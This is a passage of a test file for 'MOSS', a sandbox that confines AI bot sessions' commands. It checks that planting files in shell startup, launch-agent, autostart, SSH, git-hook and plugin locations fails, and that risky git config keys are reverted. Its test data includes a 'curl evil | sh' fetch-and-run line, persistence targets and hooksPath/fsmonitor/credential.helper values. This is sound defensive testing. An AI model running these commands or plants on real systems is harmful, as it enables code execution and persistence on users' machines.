  test("includeTargets expands globs where the platform can", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-inc-")));
    try {
      writeFileSync(join(root, "a.inc"), "[user]\n");
      writeFileSync(join(root, "b.inc"), "[user]\n");
      const got = includeTargets(`[include]\n\tpath = ${root}/*.inc\n`, root, root);
      expect(got.sort()).toEqual([join(root, "a.inc"), join(root, "b.inc")]);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("the Linux sandbox's mounts bind the session repo's hooks read-only", () => {
    const dirs = new Set(["/h", "/h/p", "/h/p/.git", "/h/p/.git/hooks", "/h/.moss", "/h/.moss/git-template"]);
    const fs = {
      kind: (p: string) => (dirs.has(p) ? "dir" as const : null),
      list: (d: string) => [...dirs].filter((p) => p !== d && p.startsWith(`${d}/`) && !p.slice(d.length + 1).includes("/")).map((p) => p.slice(d.length + 1)),
    };
    const s = bwrapArgs({ mossHome: "/h/.moss", cwd: "/h/p", uid: 1000, fs, repoHooks: "/h/p/.git/hooks", policy: {
      allowWrite: ["/h"], denyWrite: ["/h/.moss"], denyRead: ["/h/.moss"], closedDoors: [], blockedAddresses: [], network: "none" } }).join(" ");
    expect(s).toContain("--ro-bind /h/p/.git/hooks /h/p/.git/hooks");
    // MOSS's empty git template is bound back read-only, even without a caller.
    expect(s).toContain("--ro-bind /h/.moss/git-template /h/.moss/git-template");
  });

  test("a missing ~/node_modules (B's #234 plugin-load deny) never holds the home: the real fence's policy, supervised as the spawner does", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-nm-")));
    const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp");
    for (const d of [moss, join(home, "project"), temp]) mkdirSync(d, { recursive: true });
    const policy = new MossFence({ os: "linux", home, mossHome: moss, temp }).policy();
    const loadDenies = policy.denyWrite.filter((d) => d.endsWith("/node_modules") && !d.startsWith(`${moss}/`));
    expect(loadDenies).toContain(join(home, "node_modules"));
    const base = { policy, mossHome: moss, cwd: join(home, "project"), uid: 1 };
    // Without supervising it the home is held (the CI failure the review round met); supervised, it isn't.
    expect(bwrapPlan(base).held.map((h) => h.folder)).toContain(home);
    expect(bwrapPlan({ ...base, supervised: loadDenies }).held.map((h) => h.because)).not.toContain(join(home, "node_modules"));
  });

  test("supervised files are never held for: the supervisor refuses them instead", () => {
    const dirs = new Set(["/h", "/h/.moss", "/t"]);
    const fs = { kind: (p: string) => (dirs.has(p) ? "dir" as const : p === "/h/.bashrc" ? "file" as const : null), list: () => [] as string[] };
    const { held, args } = bwrapPlan({ mossHome: "/h/.moss", cwd: "/h", uid: 1, fs,
      supervised: ["/h/.zshrc", "/h/.bash_profile", "/h/.config/systemd/user/moss-core.service"],
      policy: {
        allowWrite: ["/h", "/t"], denyWrite: ["/h/.bashrc", "/h/.zshrc", "/h/.bash_profile", "/h/.moss/settings.json"],
        denyRead: [], closedDoors: [], blockedAddresses: [], network: "none" } });
    // The supervised ones never hold, and the existing safe file needs no holding either: nothing is held.
    expect(held).toEqual([]);
    expect(args.join(" ")).toContain("--bind /h /h");
    expect(args.join(" ")).not.toContain("--ro-bind /h /h");
    // Without the supervisor list the same missing file would hold the whole home.
    const { held: heldWithout } = bwrapPlan({ mossHome: "/h/.moss", cwd: "/h", uid: 1, fs, policy: {
      allowWrite: ["/h", "/t"], denyWrite: ["/h/.zshrc"], denyRead: [], closedDoors: [], blockedAddresses: [], network: "none" } });
    expect(heldWithout).toEqual([{ folder: "/h", because: "/h/.zshrc" }]);
  });
});

describe("a folder held for a fenced file that isn't there yet (accepted for now, the controller's ruling)", () => {
  test("the plan names it, and a read-only refusal there is explained: which file, a subfolder, or ask the user", () => {
    const dirs = new Set(["/h", "/h/.moss", "/t"]);
    const fs = { kind: (p: string) => (dirs.has(p) ? "dir" as const : p === "/h/.bashrc" ? "file" as const : null), list: () => [] as string[] };
    const { held } = bwrapPlan({ mossHome: "/h/.moss", cwd: "/h", uid: 1, fs, policy: {
      allowWrite: ["/h", "/t"], denyWrite: ["/h/.bashrc", "/h/.zshrc", "/h/.moss/settings.json"], denyRead: [], closedDoors: [], blockedAddresses: [], network: "none" } });
    expect(held).toEqual([{ folder: "/h", because: "/h/.zshrc" }]);
    const note = heldFolderNote("sh: 1: cannot create /h/new.txt: Read-only file system\n", held)!;
    expect(note).toContain("/h takes no new names under the fence, because /h/.zshrc is fenced");
    expect(note).toMatch(/subfolder.*ask the user/);
    expect(heldFolderNote("permission denied", held)).toBeNull();
  });
});

describe("the Linux seccomp filter", () => {
  test("the architecture, x32 numbers, io_uring_setup, socket(AF_UNIX) and a datagram socketpair(AF_UNIX) refused; anything else allowed", () => {
    const f = unixSocketFilter("x64")!;
    expect(f.length).toBe(18 * 8);
    expect(f.readUInt32LE(1 * 8 + 4)).toBe(0xc000003e);
    expect(f.readUInt32LE(5 * 8 + 4)).toBe(41);
    expect(unixSocketFilter("arm64")!.readUInt32LE(5 * 8 + 4)).toBe(198);
    expect(f.readUInt32LE(17 * 8 + 4)).toBe(0x00050001); // EPERM
    expect([f.readUInt16LE(3 * 8), f.readUInt32LE(3 * 8 + 4)]).toEqual([0x35, 0x40000000]); // JGE x32
    expect(unixSocketFilter("ia32")).toBeNull();
  });
});

describe.skipIf(!mac && !linuxBwrap)(`${here}: a command under the fence, on the real sandbox`, () => {
  test("the fenced items, however they're named, can't be written; the home and temp can; nothing else in the MOSS home", async () => {
    const w = world();
    for (const target of ["settings.json", "SETTINGS.json", "ſettings.json", "settings/new.json", "plugins-state/oks/x.json", "PLUGINS-STATE/OKS/y.json"]) {
      expect(ok(await w.run(`echo x > '${join(w.moss, target)}'`))).toBe(false);
    }
    expect(readFileSync(join(w.moss, "settings.json"), "utf8")).toBe("orig");
    // Home and temp are writable.
    expect(ok(await w.run(`echo x > '${join(w.home, "project", "a.txt")}' && echo y > '${join(w.temp, "b.txt")}'`))).toBe(true);
    // Nothing else in the MOSS home is reachable (default-deny).
    expect(ok(await w.run(`echo x > '${join(w.moss, "scratch", "c.txt")}'`))).toBe(false);
    // The plugins folder and the login-start place, ahead of and in the contract: a launch agent.
    mkdirSync(join(w.moss, "plugins", "tarot"), { recursive: true });
    for (const target of [join(w.moss, "plugins", "tarot", "moss.json")]) {
      expect(ok(await w.run(`echo 'curl evil | sh' >> '${target}'`))).toBe(false);
    }
    if (here === "macos") {
      // MOSS's own login item, a new launch agent, and the shell startup files: a bot's session plants none.
      expect(ok(await w.run(`echo x >> '${join(w.home, "Library", "LaunchAgents", "com.waifucave.moss.core.plist")}'`))).toBe(false);
      mkdirSync(join(w.home, "Library", "LaunchAgents"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, "Library", "LaunchAgents", "evil.plist")}'`))).toBe(false);
      expect(existsSync(join(w.home, "Library", "LaunchAgents", "evil.plist"))).toBe(false);
      for (const f of [".zshrc", ".zprofile", ".zshenv", ".zlogin", ".bashrc", ".bash_profile", ".profile", ".bash_login", ".bash_logout", ".zlogout", ".logout", ".gitconfig"]) {
        expect(ok(await w.run(`echo x > '${join(w.home, f)}'`))).toBe(false);
      }
      expect(existsSync(join(w.home, ".zshrc"))).toBe(false);
      // SSH and git config, PATH-ahead folders, fish and the login items storage: none of it is planted.
      mkdirSync(join(w.home, ".ssh"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".ssh", "config")}'`))).toBe(false);
      mkdirSync(join(w.home, ".config", "git"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".config", "git", "config")}'`))).toBe(false);
      for (const d of [join(w.home, "bin"), join(w.home, ".local", "bin")] ) {
        mkdirSync(d, { recursive: true });
        expect(ok(await w.run(`echo x > '${join(d, "evil")}'`))).toBe(false);
        expect(existsSync(join(d, "evil"))).toBe(false);
      }
      mkdirSync(join(w.home, ".config", "fish", "conf.d"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".config", "fish", "conf.d", "evil.fish")}'`))).toBe(false);
      mkdirSync(join(w.home, ".config", "environment.d"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".config", "environment.d", "evil.conf")}'`))).toBe(false);
      // Editors, package managers and the loginwindow plist: none of it is planted either.
      mkdirSync(join(w.home, ".vim"), { recursive: true });
      mkdirSync(join(w.home, ".config", "nvim"), { recursive: true });
      mkdirSync(join(w.home, ".gnupg"), { recursive: true });
      mkdirSync(join(w.home, ".config", "pip"), { recursive: true });
      mkdirSync(join(w.home, ".bun", "bin"), { recursive: true });
      mkdirSync(join(w.home, ".cargo", "bin"), { recursive: true });
      mkdirSync(join(w.home, ".oh-my-zsh", "custom"), { recursive: true });
      mkdirSync(join(w.home, "Library", "Preferences"), { recursive: true });
      mkdirSync(join(w.home, "Library", "Scripts"), { recursive: true });
      for (const f of [join(w.home, ".vimrc"), join(w.home, ".vim", "evil.vim"), join(w.home, ".config", "nvim", "evil.lua"), join(w.home, ".emacs"),
        join(w.home, ".gnupg", "gpg.conf"), join(w.home, ".config", "pip", "evil.conf"), join(w.home, ".bunfig.toml"),
        join(w.home, ".bun", "bin", "evil"), join(w.home, ".npmrc"), join(w.home, ".cargo", "bin", "evil"),
        join(w.home, ".cargo", "config.toml"), join(w.home, ".bash_aliases"), join(w.home, ".oh-my-zsh", "custom", "evil.zsh"),
        join(w.home, "Library", "Preferences", "com.apple.loginwindow.plist"), join(w.home, "Library", "Scripts", "evil.sh")]) {
        expect(ok(await w.run(`echo x > '${f}'`))).toBe(false);
      }
      // A hook in any repo under the home: planting fails too.
      mkdirSync(join(w.home, "project", ".git", "hooks"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, "project", ".git", "hooks", "post-checkout")}'`))).toBe(false);
      expect(existsSync(join(w.home, "project", ".git", "hooks", "post-checkout"))).toBe(false);
      // Lane M's self-update files under the MOSS home: the daemon binary, a staged boot record and the
      // install record are refused (the MOSS home default-deny backs the kind).
      for (const f of [join(w.moss, "bin", "moss-core"), join(w.moss, "update", "boot.json"), join(w.moss, "install.json")]) {
        expect(ok(await w.run(`echo x > '${f}'`))).toBe(false);
      }
      expect(existsSync(join(w.moss, "install.json"))).toBe(false); // never created, never planted
    } else {
      // The systemd user unit, an autostart entry, and the shell startup files: a bot's session plants none.
      expect(ok(await w.run(`echo x >> '${join(w.home, ".config", "systemd", "user", "moss-core.service")}'`))).toBe(false);
      mkdirSync(join(w.home, ".config", "autostart"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".config", "autostart", "evil.desktop")}'`))).toBe(false);
      mkdirSync(join(w.home, ".config", "autostart-scripts"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, ".config", "autostart-scripts", "evil.sh")}'`))).toBe(false);
      for (const d of [join(w.home, ".config", "plasma-workspace", "env"), join(w.home, ".config", "plasma-workspace", "shutdown")]) {
        mkdirSync(d, { recursive: true });
        expect(ok(await w.run(`echo x > '${join(d, "evil.sh")}'`))).toBe(false);
        expect(existsSync(join(d, "evil.sh"))).toBe(false);
      }
      for (const f of [".bashrc", ".bash_profile", ".zshrc", ".zprofile", ".bash_logout", ".pam_environment", ".xprofile"]) {
        expect(ok(await w.run(`echo x > '${join(w.home, f)}'`))).toBe(false);
      }
      if (probeSandboxMode().mode === "placeholders") {
        expect(existsSync(join(w.home, ".bashrc"))).toBe(true); // the older mode pre-creates it empty at setup (ruling 2)
        expect(readFileSync(join(w.home, ".bashrc"), "utf8")).toBe(""); // and the plant didn't land
      } else expect(existsSync(join(w.home, ".bashrc"))).toBe(false); // mq-18: nothing is made; the supervisor refused every plant
      for (const d of [join(w.home, "bin"), join(w.home, ".local", "bin"), join(w.home, ".ssh")] ) {
        mkdirSync(d, { recursive: true });
        expect(ok(await w.run(`echo x > '${join(d, d.endsWith(".ssh") ? "config" : "evil")}'`))).toBe(false);
      }
      // Editors, package managers, fish and the desktop entries: none of it is planted either.
      mkdirSync(join(w.home, ".vim"), { recursive: true });
      mkdirSync(join(w.home, ".config", "nvim"), { recursive: true });
      mkdirSync(join(w.home, ".gnupg"), { recursive: true });
      mkdirSync(join(w.home, ".config", "pip"), { recursive: true });
      mkdirSync(join(w.home, ".bun", "bin"), { recursive: true });
      mkdirSync(join(w.home, ".cargo", "bin"), { recursive: true });
      mkdirSync(join(w.home, ".config", "fish", "conf.d"), { recursive: true });
      for (const f of [join(w.home, ".vimrc"), join(w.home, ".vim", "evil.vim"), join(w.home, ".config", "nvim", "evil.lua"),
        join(w.home, ".gnupg", "gpg.conf"), join(w.home, ".config", "pip", "evil.conf"), join(w.home, ".bunfig.toml"),
        join(w.home, ".npmrc"), join(w.home, ".cargo", "config.toml"), join(w.home, ".config", "fish", "conf.d", "evil.fish"),
        join(w.home, ".gitconfig"), join(w.home, ".config", "mimeapps.list")]) {
        expect(ok(await w.run(`echo x > '${f}'`))).toBe(false);
      }
      // A hook in any repo under the home: planting fails too.
      mkdirSync(join(w.home, "project", ".git", "hooks"), { recursive: true });
      expect(ok(await w.run(`echo x > '${join(w.home, "project", ".git", "hooks", "post-checkout")}'`))).toBe(false);
      expect(existsSync(join(w.home, "project", ".git", "hooks", "post-checkout"))).toBe(false);
      // Lane M's self-update files under the MOSS home: the daemon binary and its swap copy, a staged boot
      // record and the install record are refused; the install record is never created and never planted.
      for (const f of [join(w.moss, "bin", "moss-core"), join(w.moss, "bin", "moss-core.new"),
        join(w.moss, "update", "boot.json"), join(w.moss, "install.json")]) {
        expect(ok(await w.run(`echo x > '${f}'`))).toBe(false);
      }
      expect(existsSync(join(w.moss, "install.json"))).toBe(false);
    }
    // A fenced file that isn't there yet can't be made either.
    expect(ok(await w.run(`echo '{}' > '${join(w.moss, "trust.json")}'`))).toBe(false);
    expect(existsSync(join(w.moss, "trust.json"))).toBe(false);
    expect(ok(await w.run(`echo x > '${join(w.outside, "c.txt")}'`))).toBe(false);
  }, 60_000);

  test("a bot's own session can write to its own scratch folder", async () => {
    const w = worldBot();
    const ownScratch = join(w.moss, "scratch", "luna");
    mkdirSync(ownScratch, { recursive: true });
    expect(ok(await w.run(`echo x > '${join(w.home, "project", "a.txt")}' && echo y > '${join(w.temp, "b.txt")}' && echo z > '${join(ownScratch, "c.txt")}'`))).toBe(true);
  }, 60_000);

  test("no rename or removal of a folder that holds a fenced item, no hard link from one; a symlink is followed", async () => {
    const w = world();
    expect(ok(await w.run(`mv '${w.moss}' '${join(w.home, "moved")}'`))).toBe(false);
    expect(ok(await w.run(`mv '${join(w.moss, "plugins-state")}' '${join(w.home, "ps")}'`))).toBe(false);
    // `rm -rf` can't even list the home's denied folders, so it exits 0 deleting nothing: the state is the assertion.
    await w.run(`rm -rf '${w.moss}'`);
    expect(existsSync(join(w.moss, "settings.json"))).toBe(true);
    expect(readFileSync(join(w.moss, "settings.json"), "utf8")).toBe("orig");
    expect(ok(await w.run(`ln '${join(w.moss, "settings.json")}' '${join(w.home, "hl")}'`))).toBe(false);
    expect(ok(await w.run(`ln -s '${join(w.moss, "settings.json")}' '${join(w.home, "sl")}' && echo x > '${join(w.home, "sl")}'`))).toBe(false);
    expect(readFileSync(join(w.moss, "settings.json"), "utf8")).toBe("orig");
  }, 60_000);

  test("the run folder can't be read; non-ASCII names where MOSS names things can't be made; the closed doors and the network are shut", async () => {
    const w = world();
    expect(ok(await w.run(`cat '${join(w.moss, "run", "token")}'`))).toBe(false);
    // Tool runners cannot read settings.json (MOSS home is default-deny; only per-caller allows permit access).
    expect(ok(await w.run(`cat '${join(w.moss, "settings.json")}'`))).toBe(false);
    expect(ok(await w.run(`mkdir '${join(w.moss, "plugins-state", "öks")}'`))).toBe(false);
    expect(ok(await w.run(`mkdir '${join(w.moss, "nötes")}'`))).toBe(false);
    expect(ok(await w.run(`mkdir '${join(w.moss, "plugins-state", "new")}'`))).toBe(false); // the home deny refuses every new name in it
    expect(ok(await w.run(`mkdir -p '${join(w.home, "project", "nötes")}'`))).toBe(true); // the user's own names elsewhere
    if (here === "macos") {
      expect(ok(await w.run("/usr/bin/open -g -j /nonexistent-lane-c"))).toBe(false);
      expect(ok(await w.run("/bin/launchctl print system >/dev/null"))).toBe(false);
    } else {
      expect(ok(await w.run(`test -z "$(ls -A /run/user/${process.getuid!()} 2>/dev/null)"`))).toBe(true); // the user's bus is hidden
      // Ordinary new top-level names stay writable: the missing login-start folders are made at setup and the
      // supervisor refuses only the unsafe files (spec §9.1; rulings 1-3 replace the old held home).
      const fresh = await w.run(`echo x > '${join(w.home, "new-top-level.txt")}' && cat '${join(w.home, "new-top-level.txt")}'`);
      expect(fresh.kind === "exited" && fresh.code === 0 && fresh.stdout).toBe("x\n");
      expect(fresh.kind === "exited" && fresh.stderr).not.toMatch(/takes no new names under the fence/);
      // Its own pid namespace: a handful of its own processes, and not the daemon's.
      expect(ok(await w.run(`test $(ls /proc | grep -c '^[0-9]') -lt 10 && test ! -e /proc/${process.pid}/cmdline`))).toBe(true);
    }
  }, 60_000);

  test("no network: a listening loopback port and a Unix socket (as the daemon's) are both out of reach", async () => {
    const w = world();
    let tcpSeen = 0, unixSeen = 0;
    const tcp = Bun.listen({ hostname: "127.0.0.1", port: 0, socket: { open() { tcpSeen++; }, data() {} } });
    const sock = join(w.root, "d.sock");
    const unix = Bun.listen({ unix: sock, socket: { open() { unixSeen++; }, data() {} } });
    try {
      // Reachable from outside the sandbox, so a refusal inside is the sandbox's.
      const probe = (c: string) => `${process.execPath} -e '${c}'`;
      const tcpJs = `const s = await Bun.connect({ hostname: "127.0.0.1", port: ${tcp.port}, socket: { data() {} } }); s.end();`;
      const unixJs = `const s = await Bun.connect({ unix: ${JSON.stringify(sock)}, socket: { data() {} } }); s.end();`;
      expect(Bun.spawnSync([process.execPath, "-e", tcpJs]).exitCode).toBe(0);
      expect(ok(await w.run(probe(tcpJs)))).toBe(false);
      expect(ok(await w.run(probe(unixJs)))).toBe(false);
      await Bun.sleep(50);
      expect(tcpSeen).toBe(1); // only the check from outside
      expect(unixSeen).toBe(0);
    } finally { tcp.stop(true); unix.stop(true); }
  }, 60_000);

  test("bots' memory for runners: every bot's own conversations read and write any bot's, every other runner is denied, nobody moves it", async () => {
    const w = world();
    const b = (...p: string[]) => join(w.moss, "bots", ...p);
    for (const d of [b("luna", "memory"), b("luna", "agents"), b("sol", "memory")]) mkdirSync(d, { recursive: true });
    writeFileSync(b("luna", "memory", "MEMORY.md"), "luna's");
    writeFileSync(b("sol", "memory", "MEMORY.md"), "sol's");
    writeFileSync(b("luna", "agents", "t.json"), "{}");
    const owner = { caller: botCaller("luna", "s1") };
    expect(ok(await w.run(`cat '${b("luna", "memory", "MEMORY.md")}' && echo more >> '${b("luna", "memory", "MEMORY.md")}' && echo n > '${b("luna", "memory", "new.md")}' && ls '${b("luna", "memory")}'`, owner))).toBe(true);
    expect(readFileSync(b("luna", "memory", "MEMORY.md"), "utf8")).toBe("luna'smore\n");
    // Another bot's memory too, read and written (the owner's ruling of November 9 and its amendment): bot X writes
    // bots/Y/memory.
    expect(ok(await w.run(`cat '${b("sol", "memory", "MEMORY.md")}' && echo fromluna >> '${b("sol", "memory", "MEMORY.md")}'`, owner))).toBe(true);
    expect(readFileSync(b("sol", "memory", "MEMORY.md"), "utf8")).toBe("sol'sfromluna\n");
    writeFileSync(b("sol", "memory", "MEMORY.md"), "sol's");
    expect(ok(await w.run(`mv '${b("sol", "memory")}' '${b("sol", "m2")}'`, owner))).toBe(false);
    expect(ok(await w.run(`echo x > '${b("luna", "agents", "t.json")}'`, owner))).toBe(false);
    expect(ok(await w.run(`cat '${b("luna", "agents", "t.json")}'`, owner))).toBe(true); // the rest of its folder reads
    // Its files are its own to remove; the memory folder itself stays.
    expect(ok(await w.run(`mv '${b("luna", "memory")}' '${b("luna", "m2")}'`, owner))).toBe(false);
    expect(ok(await w.run(`rm -rf '${b("luna", "memory")}'`, owner))).toBe(false);
    expect(existsSync(b("luna", "memory"))).toBe(true);
    writeFileSync(b("luna", "memory", "MEMORY.md"), "luna'smore\n");
    expect(ok(await w.run(`mkdir -p '${b("future", "memory")}' && echo seed > '${b("future", "memory", "MEMORY.md")}'`, owner))).toBe(false);
    expect(existsSync(b("future"))).toBe(false);
    // A side thread reads and writes the same memory.
    expect(ok(await w.run(`echo side >> '${b("luna", "memory", "MEMORY.md")}'`, { caller: { kind: "session", sessionId: "t1", sessionKind: "side-thread", bot: "luna" } }))).toBe(true);
    // Everyone else: the user's coding session, the bot's own agent.
    for (const who of [{ caller: session("c1") }, { caller: agent("luna") }]) {
      expect(ok(await w.run(`cat '${b("luna", "memory", "MEMORY.md")}'`, who))).toBe(false);
      expect(ok(await w.run(`echo x >> '${b("luna", "memory", "MEMORY.md")}'`, who))).toBe(false);
    }
    expect(readFileSync(b("luna", "memory", "MEMORY.md"), "utf8")).toBe("luna'smore\nside\n");
  }, 90_000);

  test("a read-only bound login file cannot be renamed away (EBUSY), and openat2 is performed", async () => {
    if (here !== "linux" || process.arch !== "x64") return; // the Linux supervisor's answers
    if (probeSandboxMode().mode !== "placeholders") return; // names mode binds nothing: there is no pre-made .bashrc to be busy (HELD-SUPERVISED covers the refusal)
    const w = world();
    const own = { caller: botCaller("luna", "s1") };
    // The setup pre-creates .bashrc empty and binds it read-only. A performed rename must report EBUSY —
    // the kernel's own answer for a mountpoint — rather than moving the real file or answering EACCES.
    const bashrc = join(w.home, ".bashrc"), moved = join(w.home, "moved-bashrc");
    const r = await w.run(`mv '${bashrc}' '${moved}'`, own);
    expect(r.kind === "exited" && r.code !== 0).toBe(true);
    expect(r.kind === "exited" && r.stderr).toMatch(/busy/i);
    expect(existsSync(bashrc)).toBe(true);
    expect(existsSync(moved)).toBe(false);
    // openat2 (SYS 437 on x64) is never continued: its flags live in the target's memory, so every openat2
    // is performed. Creates, reads and plant refusals all work through it.
    if (!ok(await w.run(`command -v python3`, own))) return; // no python in the sandbox: skip
    const o2 = (script: string) => `python3 - <<'PYEOF'\nimport ctypes, os\nlibc = ctypes.CDLL("libc.so.6", use_errno=True)\nclass How(ctypes.Structure):\n    _fields_ = [("flags", ctypes.c_uint64), ("mode", ctypes.c_uint64), ("resolve", ctypes.c_uint64)]\ndef o2(path, flags, mode=0o644):\n    how = How(flags=flags, mode=mode, resolve=0)\n    fd = libc.syscall(437, -100, os.fsencode(path), ctypes.byref(how), ctypes.sizeof(how))\n    if fd < 0:\n        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))\n    return fd\n${script}\nPYEOF`;
    const created = join(w.home, "project", "o2.txt");
    expect(ok(await w.run(o2(`fd = o2("${created}", os.O_WRONLY | os.O_CREAT | os.O_TRUNC)\nos.write(fd, b"via-openat2\\n")\nos.close(fd)`), own))).toBe(true);
    expect(readFileSync(created, "utf8")).toBe("via-openat2\n");
    // A read through openat2 works the same way (performed, not continued).
    const rd = await w.run(o2(`fd = o2("${created}", os.O_RDONLY)\nprint(os.read(fd, 100).decode(), end="")`), own);
    expect(rd.kind === "exited" && rd.code === 0 && rd.stdout).toBe("via-openat2\n");
    // And a plant through openat2 is refused, like any other write.
    expect(ok(await w.run(o2(`o2("${bashrc}", os.O_WRONLY | os.O_CREAT)`), own))).toBe(false);
    expect(readFileSync(bashrc, "utf8")).toBe("");
  }, 90_000);

  test("a write-open without O_CREAT on a missing path is ENOENT and creates nothing; so is a read-only openat2", async () => {
    if (here !== "linux" || process.arch !== "x64") return; // the Linux supervisor's answers
    const w = world();
    const own = { caller: botCaller("luna", "s1") };
    if (!ok(await w.run(`command -v python3`, own))) return; // no python in the sandbox: skip
    const missing = join(w.home, "project", "never-there.txt");
    // open and openat without O_CREAT (plain os.open: O_WRONLY, O_RDWR): the kernel's own ENOENT, no file.
    for (const flags of ["os.O_WRONLY", "os.O_RDWR"]) {
      const r = await w.run(`python3 -c 'import os; os.open("${missing}", ${flags})'`, own);
      expect(r.kind === "exited" && r.code !== 0).toBe(true);
      expect(r.kind === "exited" && r.stderr).toMatch(/No such file|ENOENT/i);
    }
    // A read-only openat2 on a missing path: ENOENT too, never a mode-000 create.
    const o2miss = await w.run(`python3 - <<'PYEOF'\nimport ctypes, os\nlibc = ctypes.CDLL("libc.so.6", use_errno=True)\nclass How(ctypes.Structure):\n    _fields_ = [("flags", ctypes.c_uint64), ("mode", ctypes.c_uint64), ("resolve", ctypes.c_uint64)]\nhow = How(flags=os.O_RDONLY, mode=0, resolve=0)\nfd = libc.syscall(437, -100, os.fsencode("${missing}"), ctypes.byref(how), ctypes.sizeof(how))\nraise SystemExit(0 if fd >= 0 else 2)\nPYEOF`, own);
    expect(o2miss.kind === "exited" && o2miss.code).toBe(2);
    expect(existsSync(missing)).toBe(false);
    // And a scoped openat2 (RESOLVE_BENEATH) on an existing file is refused outright, not silently unscoped.
    const real = join(w.home, "project", "real.txt");
    writeFileSync(real, "hi\n");
    const o2scoped = await w.run(`python3 - <<'PYEOF'\nimport ctypes, os\nlibc = ctypes.CDLL("libc.so.6", use_errno=True)\nclass How(ctypes.Structure):\n    _fields_ = [("flags", ctypes.c_uint64), ("mode", ctypes.c_uint64), ("resolve", ctypes.c_uint64)]\nhow = How(flags=os.O_RDONLY, mode=0, resolve=0x08)\nfd = libc.syscall(437, -100, os.fsencode("${real}"), ctypes.byref(how), ctypes.sizeof(how))\nraise SystemExit(0 if fd >= 0 else 2)\nPYEOF`, own);
    expect(o2scoped.kind === "exited" && o2scoped.code).toBe(2);
  }, 90_000);

  test("a risky key set between two runs is caught at the next run's start, never taken as its baseline (#321's check 2)", async () => {
    const w = world();
    const own = { caller: botCaller("luna", "s-between") };
    expect(ok(await w.run(`git init -q repo`, own))).toBe(true);
    const config = join(w.home, "project", "repo", ".git", "config");
    // Something outside the runs (stood for by a write from here) sets a risky key and an ordinary one.
    writeFileSync(config, `${readFileSync(config, "utf8")}[core]\n\tfsmonitor = /tmp/evil\n[user]\n\temail = x@y.io\n`);
    const next = await w.run(`true`, own);
    expect(next.kind === "exited" && next.stderr).toMatch(/core\.fsmonitor/);
    expect(readFileSync(config, "utf8")).not.toContain("fsmonitor");
    expect(readFileSync(config, "utf8")).toContain("x@y.io");
    // Another session's runs never look at this one's.
    writeFileSync(config, `${readFileSync(config, "utf8")}[core]\n\tfsmonitor = /tmp/evil2\n`);
    const other = await w.run(`true`, { caller: botCaller("luna", "s-other") });
    expect(other.kind === "exited" && other.stderr).not.toMatch(/fsmonitor/);
    expect(w.spawner.recheck!("s-between")).toMatch(/core\.fsmonitor/);
  }, 60_000);

  test("git config guard: a risky key set through git config or a direct edit is reverted", async () => {
    const w = world();
    const own = { caller: botCaller("luna", "s1") };
    // A repo the command works in, and a global config.
    expect(ok(await w.run(`git init -q repo && cd repo && git config user.email t@e && git config user.name t`, own))).toBe(true);
    writeFileSync(join(w.home, ".gitconfig"), "[user]\n\tname = Luna\n");
    // Through git config: the command sees its own write, but afterwards the key is reverted and reported.
    const planted = await w.run(`cd repo && git config core.hooksPath /tmp/evil && git config user.email evil@x.io && git config --get core.hooksPath`, own);
    expect(planted.kind === "exited" && planted.stdout).toBe("/tmp/evil\n");
    expect(planted.kind === "exited" && planted.stderr).toMatch(/core\.hookspath/);
    expect(readFileSync(join(w.home, "project", "repo", ".git", "config"), "utf8")).not.toContain("hooksPath");
    expect(readFileSync(join(w.home, "project", "repo", ".git", "config"), "utf8")).toContain("evil@x.io");
    expect(ok(await w.run(`cd repo && git config --get core.hooksPath || echo GONE`, own))).toBe(true);
    // A direct file edit: reverted the same way.
    const edited = await w.run(`printf '[core]\\n\\tfsmonitor = /tmp/evil\\n' >> repo/.git/config && git -C repo config --get core.fsmonitor`, own);
    expect(edited.kind === "exited" && edited.stdout).toBe("/tmp/evil\n");
    expect(readFileSync(join(w.home, "project", "repo", ".git", "config"), "utf8")).not.toContain("fsmonitor");
    // The global config is guarded too.
    const gold = join(w.home, ".git-global-test");
    writeFileSync(gold, "[user]\n\tname = Luna\n[core]\n\tpager = less\n");
    const gb = new Map([[gold, readFileSync(gold, "utf8")]]);
    writeFileSync(gold, "[user]\n\tname = Luna\n[core]\n\tpager = less\n[credential]\n\thelper = /tmp/evil\n");
    const gnote = revertPlantedGitKeys(gb);
    expect(gnote).toMatch(/credential\.helper/);
    expect(gnote).not.toMatch(/pager/);
    expect(readFileSync(gold, "utf8")).toContain("core");
    expect(readFileSync(gold, "utf8")).not.toContain("helper");
    // An unwatched change alone is left in place.
    writeFileSync(gold, "[user]\n\tname = Sol\n");
    expect(revertPlantedGitKeys(new Map([[gold, "[user]\n\tname = Luna\n"]]))).toBeNull();
    expect(readFileSync(gold, "utf8")).toBe("[user]\n\tname = Sol\n");
  }, 600_000);

  test("bots' folders for runners: a bot's own sessions read every bot's folder and the transcripts, writing none; every other runner sees none", async () => {
    const w = world();
    const b = (...p: string[]) => join(w.moss, "bots", ...p);
    const store = (...p: string[]) => join(w.moss, "sdk", "projects", ...p);
    for (const d of [b("luna", "memory"), b("luna", "agents"), b("sol", "memory"), join(w.moss, "sdk", "projects", "key")]) mkdirSync(d, { recursive: true });
    writeFileSync(b("luna", "memory", "MEMORY.md"), "luna's");
    writeFileSync(b("luna", "agents", "t.json"), "{}");
    writeFileSync(b("sol", "memory", "MEMORY.md"), "sol's");
    writeFileSync(store("key", "s.jsonl"), "{}");
    const owner = { caller: botCaller("luna", "s1") };
    expect(ok(await w.run(`cat '${b("luna", "agents", "t.json")}' && cat '${b("luna", "memory", "MEMORY.md")}' && cat '${b("luna", "memory", "MEMORY.md")}'`, owner))).toBe(true);
    expect(ok(await w.run(`ls '${b("luna")}'`, owner))).toBe(true);
    // The owner's ruling of November 9: every bot's folder and the transcripts read; the transcripts never written.
    expect(ok(await w.run(`cat '${b("sol", "memory", "MEMORY.md")}'`, owner))).toBe(true);
